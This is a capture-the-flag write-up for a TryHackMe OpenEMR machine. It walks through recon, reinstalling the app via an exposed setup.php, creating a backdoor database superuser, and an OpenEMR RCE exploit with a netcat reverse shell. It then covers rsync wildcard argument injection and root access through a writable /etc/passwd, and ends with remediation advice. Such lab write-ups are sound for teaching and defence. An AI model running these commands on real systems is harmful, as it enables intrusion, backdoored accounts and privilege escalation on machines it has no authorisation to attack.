# OpenEMR - TryHackMe (Hard)

**Techniques:** Exposed `setup.php` reconfiguration abuse, direct MariaDB access over a
non-standard port, OpenEMR authenticated RCE, rsync cron argument injection,
writable `/etc/passwd` privilege escalation

## Overview

An OpenEMR instance exposes its installer (`setup.php`) and admin endpoints without
authentication, and its backing MariaDB is reachable directly on a non-standard port.
Abusing the exposed setup flow (or the exposed database) lets an attacker
re-provision the application with known credentials, after which a public OpenEMR
exploit grants code execution as `www-data`. A root-run `rsync` cron job vulnerable to
argument injection escalates to a second user, and a world-writable `/etc/passwd`
provides a trivial path to root.

## Recon

```bash
nmap -sC -sV -Pn 10.114.151.59
```

```
PORT     STATE SERVICE  VERSION
21/tcp   open  ftp      vsftpd 3.0.3
22/tcp   open  ssh      OpenSSH 8.2p1 Ubuntu
80/tcp   open  http     Apache httpd 2.4.41 (Default page)
5900/tcp open  mysql    MariaDB 5.5.5-10.3.31
```

FTP allows anonymous login, port 80 only serves the default Apache page, and MariaDB
is listening directly on the network on a non-standard port (5900) - a strong hint
that the real attack surface is elsewhere, likely a second HTTP service.

Directory brute-forcing on a non-standard Apache port (8890) reveals a `/portal`
directory:

```bash
gobuster dir -u http://10.114.151.59:8890 --wordlist /usr/share/wordlists/dirb/big.txt
gobuster dir -u http://10.114.151.59:8890/portal --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt -t 50
```

![Gobuster results for port 8890](images/gobuster-8890.png)

`/portal` redirects to an OpenEMR login page. Alongside it, `admin.php` and
`setup.php` are both reachable without any authentication - `setup.php` in
particular is the OpenEMR installer and should never be exposed post-install.

![Unprotected admin.php](images/admin-php.png)
![OpenEMR setup.php page](images/setup-php.png)

## Initial Access - OpenEMR Setup Abuse

Since `setup.php` is exposed, it can be abused to reconfigure the application from
scratch rather than needing to break the existing install. Clicking through the
initial warnings reaches the configuration form:

![Setup warnings](images/setup-warnings.png)

The form is pointed at the database discovered in recon, using the MariaDB port
found by nmap and setting a known admin user:

- MySQL Server Port: `5900` (from nmap)
- DB Password: `password`
- OpenEMR Initial User: `admin` / `admin`

![Configuring OpenEMR setup with custom credentials](images/setup-form.png)

The exposed MariaDB instance can also be reached directly, independent of the setup
flow, and used to create a fully-privileged user of our own:

```bash
mysql -h 10.114.151.59 -u admin -P 5900 --ssl=0
```

```sql
CREATE USER 'noro' IDENTIFIED BY 'passwd';
GRANT ALL PRIVILEGES ON *.* TO 'noro' WITH GRANT OPTION;
```

![Successful MySQL login](images/mysql-login.png)
![Creating a new MySQL user with full privileges](images/mysql-grant.png)

Having a backdoor account directly on the database means the application's
credentials don't even need to hold - the database itself is fully exposed. Continuing
through the remaining setup steps completes the (re-)installation:

![OpenEMR installation complete](images/setup-complete.png)

Logging in to the portal now works with `admin:admin`:

![OpenEMR Admin Dashboard](images/admin-dashboard.png)

## Exploiting OpenEMR - Foothold as `www-data`

With valid admin credentials, a public exploit for this OpenEMR version provides
authenticated remote code execution:

```bash
searchsploit openemr
searchsploit -m php/webapps/45161.py
```

The exploit targets a specific OpenEMR "site" by name; it needs to be pointed at the
site ID actually in use on this install rather than the default:

```bash
sed -i "s/site=default/site=test/" 45161.py
```

Starting a listener and running the exploit against the login credentials set up
above returns a reverse shell:

```bash
nc -lvnp 6666
python2 45161.py -u admin -p admin -c 'busybox nc <LHOST> 6666 -e /bin/bash' http://10.114.151.59:8890/portal
```

![Exploit executing](images/exploit-run.png)

The shell lands as `www-data`, and a flag planted in the webroot confirms the
foothold:

```bash
cat /var/www/ThisFileIsInteresting
# THM{REDACTED}
```

## Privilege Escalation: www-data → plot_admin (rsync cron argument injection)

Checking the system crontab for anything running as a higher-privileged user:

```bash
cat /etc/crontab
```

```
* * * * * plot_admin cd /var/www/html/portal/config && rsync -t * plot_admin@127.0.0.1:~/backup
```

A job runs every minute as `plot_admin`, using a bare `*` glob as the file argument to
`rsync`. This is the same class of bug as the classic `tar` wildcard injection:
because the shell expands `*` before `rsync` ever sees it, a filename crafted to look
like an `rsync` option is passed straight through as one. Creating a file named
`-e sh shell.sh` smuggles in a `-e` (remote-shell) option pointing at a script we
control:

```bash
cd /var/www/html/portal/config
echo '#!/bin/bash' > shell.sh
echo 'busybox nc <LHOST> 7777 -e /bin/bash' >> shell.sh
touch -- "-e sh shell.sh"
```

```bash
nc -lvnp 7777
```

On the next cron tick, `rsync` interprets the crafted filename as `-e sh shell.sh`,
executing `shell.sh` through `sh` as `plot_admin` and triggering the shell back to
the listener. The user flag confirms the new context:

```bash
cat /home/plot_admin/user.txt
# [REDACTED]
```

**Why this works:** `rsync` was invoked with an unquoted glob as its only file
argument, so any filename an attacker can write into that directory is parsed as
part of the `rsync` command line. Prefixing a filename with `-e` turns it into an
arbitrary remote-shell option - identical in spirit to GTFOBins-style wildcard
injection against `tar`, `chown`, and similar tools.

## Privilege Escalation: plot_admin → root (writable `/etc/passwd`)

Checking permissions on sensitive system files turns up a serious misconfiguration:
`/etc/passwd` itself is writable by the current user, almost certainly left over
from a previous `chmod` during the box's build.

```bash
perl -e 'chmod 0777, "/etc/passwd"'
```

With write access to `/etc/passwd`, a new root-equivalent user can simply be
appended. First, a password hash is generated:

```bash
openssl passwd -1 -salt usertest test
```

Then a new line is added to `/etc/passwd` with UID/GID `0`, making the new account
root-equivalent:

```bash
echo 'usertest:[GENERATED_HASH]:0:0:root:/root:/bin/bash' >> /etc/passwd
```

Switching to the new account and spawning a shell with the inherited privileges set:

```bash
su usertest
/bin/bash -p
```

```bash
id
# uid=0(root) ...
cat /root/root.txt
# [REDACTED]
```

**Why this works:** `/etc/passwd` is parsed by every login mechanism as the
authoritative list of system accounts, including each entry's UID, GID, and shell.
Write access to it is equivalent to root, since it allows directly inserting an
account with UID `0` and a known password hash, bypassing any authentication logic
entirely.

## Root Cause & Remediation

- **Exposed `setup.php` / `admin.php`** - the OpenEMR installer and admin endpoints
  were reachable post-deployment with no authentication. Fix: remove or
  lock down `setup.php` after installation, and never expose administrative
  endpoints without authentication in front of them.
- **Database reachable directly from the network** - MariaDB was exposed on a
  routable port with weak/known credentials, allowing full application takeover
  without going through the app at all. Fix: bind database services to localhost
  or an internal-only network, with firewalling and strong, unique credentials.
- **Known OpenEMR RCE left unpatched** - the installed version was vulnerable to a
  public, authenticated exploit. Fix: keep third-party applications patched and
  track CVEs for anything internet-facing.
- **`rsync` cron job using unquoted wildcards** - allowed argument injection via a
  crafted filename, escalating from `www-data` to `plot_admin`. Fix: never pass
  globs directly to commands that accept option-like arguments; use `--` to
  terminate option parsing, or quote and validate filenames explicitly.
- **World-writable `/etc/passwd`** - a direct path to root with no further exploit
  needed. Fix: audit critical system file permissions as part of routine hardening,
  and avoid broad `chmod` operations on system files during setup/debugging.
